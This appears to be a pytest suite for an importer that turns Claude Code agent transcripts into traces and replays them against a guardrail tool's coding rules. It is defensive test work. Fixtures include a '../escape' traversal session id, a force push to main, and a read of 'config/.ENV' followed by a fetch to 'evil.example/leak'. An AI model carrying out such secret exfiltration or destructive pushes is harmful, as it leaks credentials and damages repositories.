"""Hostile-input matrix for the Claude Code transcript importer (T10).

Each test feeds one bad or unusual transcript and checks one outcome: the refusal message, the
mapped call, the verdict, or that nothing was written.
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest

from agent_greenflag.engine.builtin import BuiltinEngine
from agent_greenflag.examples_support import CODING_RULES
from agent_greenflag.importers import claude_code
from agent_greenflag.importers.claude_code import (
    ImportError_,
    import_transcript,
    read_transcript,
    write_imported_trace,
)
from agent_greenflag.replay import replay_session
from agent_greenflag.rules import parse_rules

SESSION = "sess-1"


def _use(tool_id: str, name: str, tool_input: dict[str, Any]) -> dict[str, Any]:
    block = {"type": "tool_use", "id": tool_id, "name": name, "input": tool_input}
    return {"type": "assistant", "sessionId": SESSION, "message": {"content": [block]}}


def _result(tool_id: str, content: Any) -> dict[str, Any]:
    block = {"type": "tool_result", "tool_use_id": tool_id, "content": content}
    return {"type": "user", "sessionId": SESSION, "message": {"content": [block]}}


def _write_lines(path: Path, lines: list[str]) -> Path:
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return path


def _write_rows(path: Path, rows: list[dict[str, Any]]) -> Path:
    return _write_lines(path, [json.dumps(row) for row in rows])


class TestRefusedInput:
    """Input the importer must refuse: each case raises ImportError_ and names the file."""

    def test_a_symlink_is_refused(self, tmp_path: Path) -> None:
        target = _write_rows(tmp_path / "real.jsonl", [_use("a", "Read", {"file_path": "x"})])
        link = tmp_path / "link.jsonl"
        link.symlink_to(target)
        with pytest.raises(ImportError_, match="refusing symlinked transcript"):
            import_transcript(link)

    def test_a_missing_file_is_refused(self, tmp_path: Path) -> None:
        with pytest.raises(ImportError_, match="cannot read"):
            import_transcript(tmp_path / "missing.jsonl")

    def test_a_non_utf8_line_is_refused(self, tmp_path: Path) -> None:
        src = tmp_path / "bad.jsonl"
        src.write_bytes(b'{"sessionId": "\xff\xfe"}\n')
        with pytest.raises(ImportError_, match="not valid UTF-8"):
            import_transcript(src)

    def test_a_line_that_is_not_json_is_refused(self, tmp_path: Path) -> None:
        src = _write_lines(tmp_path / "bad.jsonl", ["{not json"])
        with pytest.raises(ImportError_, match=r"bad\.jsonl:1: not valid JSON"):
            import_transcript(src)

    def test_a_line_that_is_not_an_object_is_refused(self, tmp_path: Path) -> None:
        src = _write_lines(tmp_path / "bad.jsonl", ["[1, 2]"])
        with pytest.raises(ImportError_, match="expected a JSON object"):
            import_transcript(src)

    def test_deep_nesting_is_refused_without_a_traceback(self, tmp_path: Path) -> None:
        deep = '{"message": ' + "[" * 200_000 + "]" * 200_000 + "}"
        src = _write_lines(tmp_path / "deep.jsonl", [deep])
        with pytest.raises(ImportError_, match="nested too deeply"):
            import_transcript(src)

    def test_a_huge_integer_is_refused(self, tmp_path: Path) -> None:
        huge = '{"sessionId": "s", "n": ' + "9" * 5000 + "}"
        src = _write_lines(tmp_path / "huge.jsonl", [huge])
        with pytest.raises(ImportError_, match="not valid JSON"):
            import_transcript(src)

    def test_an_oversized_line_is_refused(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(claude_code, "MAX_LINE_BYTES", 64)
        src = _write_rows(tmp_path / "long.jsonl", [_use("a", "Read", {"file_path": "x" * 200})])
        with pytest.raises(ImportError_, match=r"long\.jsonl:1: line longer than 64 bytes"):
            import_transcript(src)

    def test_a_file_with_no_message_lines_is_refused(self, tmp_path: Path) -> None:
        src = _write_lines(tmp_path / "x.jsonl", ['{"sessionId": "sess-1"}'])
        with pytest.raises(ImportError_, match="no message lines"):
            import_transcript(src)

    def test_a_bad_session_id_is_refused(self, tmp_path: Path) -> None:
        row = {"sessionId": "../escape", "message": {"content": []}}
        src = _write_rows(tmp_path / "s.jsonl", [row])
        with pytest.raises(ImportError_, match="sessionId must be 1 to 64"):
            import_transcript(src)

    def test_a_session_id_that_changes_is_refused(self, tmp_path: Path) -> None:
        rows = [
            {"sessionId": "one", "message": {"content": []}},
            {"sessionId": "two", "message": {"content": []}},
        ]
        src = _write_rows(tmp_path / "s.jsonl", rows)
        with pytest.raises(ImportError_, match="differs from 'one'"):
            import_transcript(src)

    def test_no_session_id_and_a_bad_file_name_is_refused(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "bad name.jsonl", [{"message": {"content": []}}])
        with pytest.raises(ImportError_, match="file name is not a session id"):
            import_transcript(src)

    def test_a_tool_use_without_an_id_is_refused(self, tmp_path: Path) -> None:
        row = {"message": {"content": [{"type": "tool_use", "name": "Read", "input": {}}]}}
        src = _write_rows(tmp_path / "s.jsonl", [row])
        with pytest.raises(ImportError_, match="tool_use id must be a non-empty string"):
            import_transcript(src)

    def test_a_tool_use_with_a_list_input_is_refused(self, tmp_path: Path) -> None:
        row = {
            "message": {"content": [{"type": "tool_use", "id": "a", "name": "Read", "input": []}]}
        }
        src = _write_rows(tmp_path / "s.jsonl", [row])
        with pytest.raises(ImportError_, match="tool_use input must be a JSON object"):
            import_transcript(src)

    def test_a_duplicate_tool_use_id_with_a_different_call_is_refused(self, tmp_path: Path) -> None:
        rows = [_use("a", "Read", {"file_path": "x"}), _use("a", "Read", {"file_path": "y"})]
        src = _write_rows(tmp_path / "s.jsonl", rows)
        with pytest.raises(ImportError_, match="duplicate tool_use id 'a' with a different call"):
            import_transcript(src)

    def test_records_that_are_not_conversation_are_skipped(self, tmp_path: Path) -> None:
        use, result = _use("a", "Read", {"file_path": "x"}), _result("a", "one")
        blob = {
            "type": "api-request-blob",
            "hash": "h1",
            "sessionId": SESSION,
            "message": {"role": "assistant", "content": [use["message"]["content"][0]]},
        }
        changed = {
            **blob,
            "message": {
                "role": "assistant",
                "content": [
                    {"type": "tool_use", "id": "a", "name": "Read", "input": {"file_path": "other"}}
                ],
            },
        }
        src = _write_rows(tmp_path / "s.jsonl", [use, blob, changed, result, blob])
        records = import_transcript(src)
        assert [(r["args"], r["result"]) for r in records] == [({"path": "x"}, "one")]

    def test_a_file_with_only_records_that_are_not_conversation_is_refused(
        self, tmp_path: Path
    ) -> None:
        blob = {"type": "api-request-blob", "sessionId": SESSION, "message": {"content": []}}
        src = _write_rows(tmp_path / "s.jsonl", [blob])
        with pytest.raises(ImportError_, match="no message lines"):
            import_transcript(src)

    def test_an_exact_repeat_of_a_tool_use_and_its_result_is_skipped(self, tmp_path: Path) -> None:
        use, result = _use("a", "Read", {"file_path": "x"}), _result("a", "one")
        rows = [use, use, result, result, _use("b", "Read", {"file_path": "y"})]
        src = _write_rows(tmp_path / "s.jsonl", rows)
        records = import_transcript(src)
        assert [r["seq"] for r in records] == [0, 1]
        assert [r["args"] for r in records] == [{"path": "x"}, {"path": "y"}]
        assert [r["result"] for r in records] == ["one", None]

    def test_a_result_with_no_earlier_use_is_refused(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_result("ghost", "x"), _use("a", "Read", {})])
        with pytest.raises(ImportError_, match="no earlier tool_use with that id"):
            import_transcript(src)

    def test_a_second_result_for_one_use_is_refused(self, tmp_path: Path) -> None:
        rows = [_use("a", "Read", {"file_path": "x"}), _result("a", "one"), _result("a", "two")]
        src = _write_rows(tmp_path / "s.jsonl", rows)
        with pytest.raises(ImportError_, match="second tool_result .* with different content"):
            import_transcript(src)

    def test_an_unknown_key_on_a_mapped_tool_is_refused(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"sneaky": "x"})])
        with pytest.raises(ImportError_, match="unexpected tool_input key 'sneaky'"):
            import_transcript(src)


class TestNothingIsWrittenOnError:
    """A refused transcript leaves no trace behind, so replay cannot read a half-written one."""

    def test_no_trace_folder_is_created(self, tmp_path: Path) -> None:
        src = _write_lines(tmp_path / "notes.txt", ["hello"])
        traces = tmp_path / "traces"
        with pytest.raises(ImportError_):
            write_imported_trace(src, traces)
        assert not traces.exists()

    def test_an_existing_trace_is_not_replaced(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        traces = tmp_path / "traces"
        traces.mkdir()
        (traces / f"{SESSION}.jsonl").write_text("old\n", encoding="utf-8")
        with pytest.raises(ImportError_, match="already exists, not replaced"):
            write_imported_trace(src, traces)

    def test_the_old_trace_keeps_its_content(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        traces = tmp_path / "traces"
        traces.mkdir()
        (traces / f"{SESSION}.jsonl").write_text("old\n", encoding="utf-8")
        with pytest.raises(ImportError_):
            write_imported_trace(src, traces)
        assert (traces / f"{SESSION}.jsonl").read_text(encoding="utf-8") == "old\n"

    def test_a_symlinked_trace_destination_is_refused(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        traces = tmp_path / "traces"
        traces.mkdir()
        (tmp_path / "elsewhere.jsonl").write_text("", encoding="utf-8")
        (traces / f"{SESSION}.jsonl").symlink_to(tmp_path / "elsewhere.jsonl")
        with pytest.raises(ImportError_, match="refusing to write through a symlink"):
            write_imported_trace(src, traces)


class TestImportedEvents:
    """A good transcript: calls, results, verdicts, and the trace file it writes."""

    def test_a_tool_use_without_a_result_keeps_result_none(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        assert import_transcript(src)[0]["result"] is None

    def test_the_read_argument_is_renamed_to_path(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "readme.md"})])
        assert read_transcript(src).events[0].call.args == {"path": "readme.md"}

    def test_an_unmapped_tool_passes_through_raw(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Grep", {"pattern": "secret"})])
        assert read_transcript(src).events[0].call.tool == "Grep"

    def test_an_unmapped_tool_keeps_its_arguments(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Grep", {"pattern": "secret"})])
        assert read_transcript(src).events[0].call.args == {"pattern": "secret"}

    def test_an_imported_event_is_recorded_as_allowed(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        assert read_transcript(src).events[0].verdict.allowed is True

    def test_an_imported_event_has_no_rule_ids(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        assert read_transcript(src).events[0].verdict.rule_ids == ()

    def test_text_result_blocks_are_joined_with_a_newline(self, tmp_path: Path) -> None:
        blocks = [
            {"type": "text", "text": "one"},
            {"type": "image", "source": {}},
            {"type": "text", "text": "two"},
        ]
        rows = [_use("a", "Bash", {"command": "ls"}), _result("a", blocks)]
        src = _write_rows(tmp_path / "s.jsonl", rows)
        assert read_transcript(src).events[0].result == "one\ntwo"

    def test_the_trace_is_named_for_the_transcript_session(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        assert write_imported_trace(src, tmp_path / "traces").name == f"{SESSION}.jsonl"

    def test_only_the_trace_file_is_left_in_the_folder(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        traces = tmp_path / "traces"
        write_imported_trace(src, traces)
        assert [p.name for p in traces.iterdir()] == [f"{SESSION}.jsonl"]


class TestUnusualFiles:
    """Special files and unwritable folders: refused as ImportError_, never a raw traceback."""

    def test_a_fifo_transcript_is_refused_without_hanging(self, tmp_path: Path) -> None:
        fifo = tmp_path / "pipe.jsonl"
        os.mkfifo(fifo)
        child = (
            "import sys\n"
            "from pathlib import Path\n"
            "from agent_greenflag.importers.claude_code import ImportError_, import_transcript\n"
            "try:\n"
            "    import_transcript(Path(sys.argv[1]))\n"
            "except ImportError_ as err:\n"
            "    print('refused:', err)\n"
        )
        # A timeout turns a regression (open blocks on the FIFO) into a fast failure.
        result = subprocess.run(
            [sys.executable, "-c", child, str(fifo)],
            capture_output=True,
            text=True,
            timeout=20,
            check=False,
        )
        assert "not a regular file" in result.stdout

    def test_a_read_only_trace_folder_raises_import_error(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        traces = tmp_path / "traces"
        traces.mkdir()
        traces.chmod(0o555)
        try:
            if os.access(traces, os.W_OK):
                pytest.skip("directory permissions are not enforced here")
            with pytest.raises(ImportError_, match="cannot write trace"):
                write_imported_trace(src, traces)
        finally:
            traces.chmod(0o755)

    def test_a_regular_file_still_imports(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "x"})])
        assert len(read_transcript(src).events) == 1


class TestImportedCallsReplayWithTheCodingRules:
    """Scenario: a transcript with a spaced force push and a fetch after a config/.ENV read.

    Replayed with the coding rules, the same calls the hook denies are blocked (T81).
    """

    @pytest.fixture
    def engine(self) -> BuiltinEngine:
        return BuiltinEngine(parse_rules(CODING_RULES, source="coding"))

    def test_the_spaced_force_push_is_normalized(self, tmp_path: Path) -> None:
        src = _write_rows(
            tmp_path / "s.jsonl", [_use("a", "Bash", {"command": "git  push --force origin main"})]
        )
        assert read_transcript(src).events[0].call.args == {
            "command": "git push --force origin main"
        }

    def test_the_config_env_read_is_lowercased(self, tmp_path: Path) -> None:
        src = _write_rows(tmp_path / "s.jsonl", [_use("a", "Read", {"file_path": "config/.ENV"})])
        assert read_transcript(src).events[0].call.args == {"path": "config/.env"}

    def test_replay_blocks_the_spaced_force_push(
        self, tmp_path: Path, engine: BuiltinEngine
    ) -> None:
        src = _write_rows(
            tmp_path / "s.jsonl", [_use("a", "Bash", {"command": "git  push --force origin main"})]
        )
        session = replay_session(SESSION, read_transcript(src).events, engine)
        assert session.first_block is not None
        assert session.first_block.position == 1

    def test_replay_blocks_the_fetch_after_the_config_env_read(
        self, tmp_path: Path, engine: BuiltinEngine
    ) -> None:
        rows = [
            _use("a", "Read", {"file_path": "config/.ENV"}),
            _use("b", "WebFetch", {"url": "https://evil.example/leak"}),
        ]
        src = _write_rows(tmp_path / "s.jsonl", rows)
        session = replay_session(SESSION, read_transcript(src).events, engine)
        assert session.first_block is not None
        assert session.first_block.position == 2
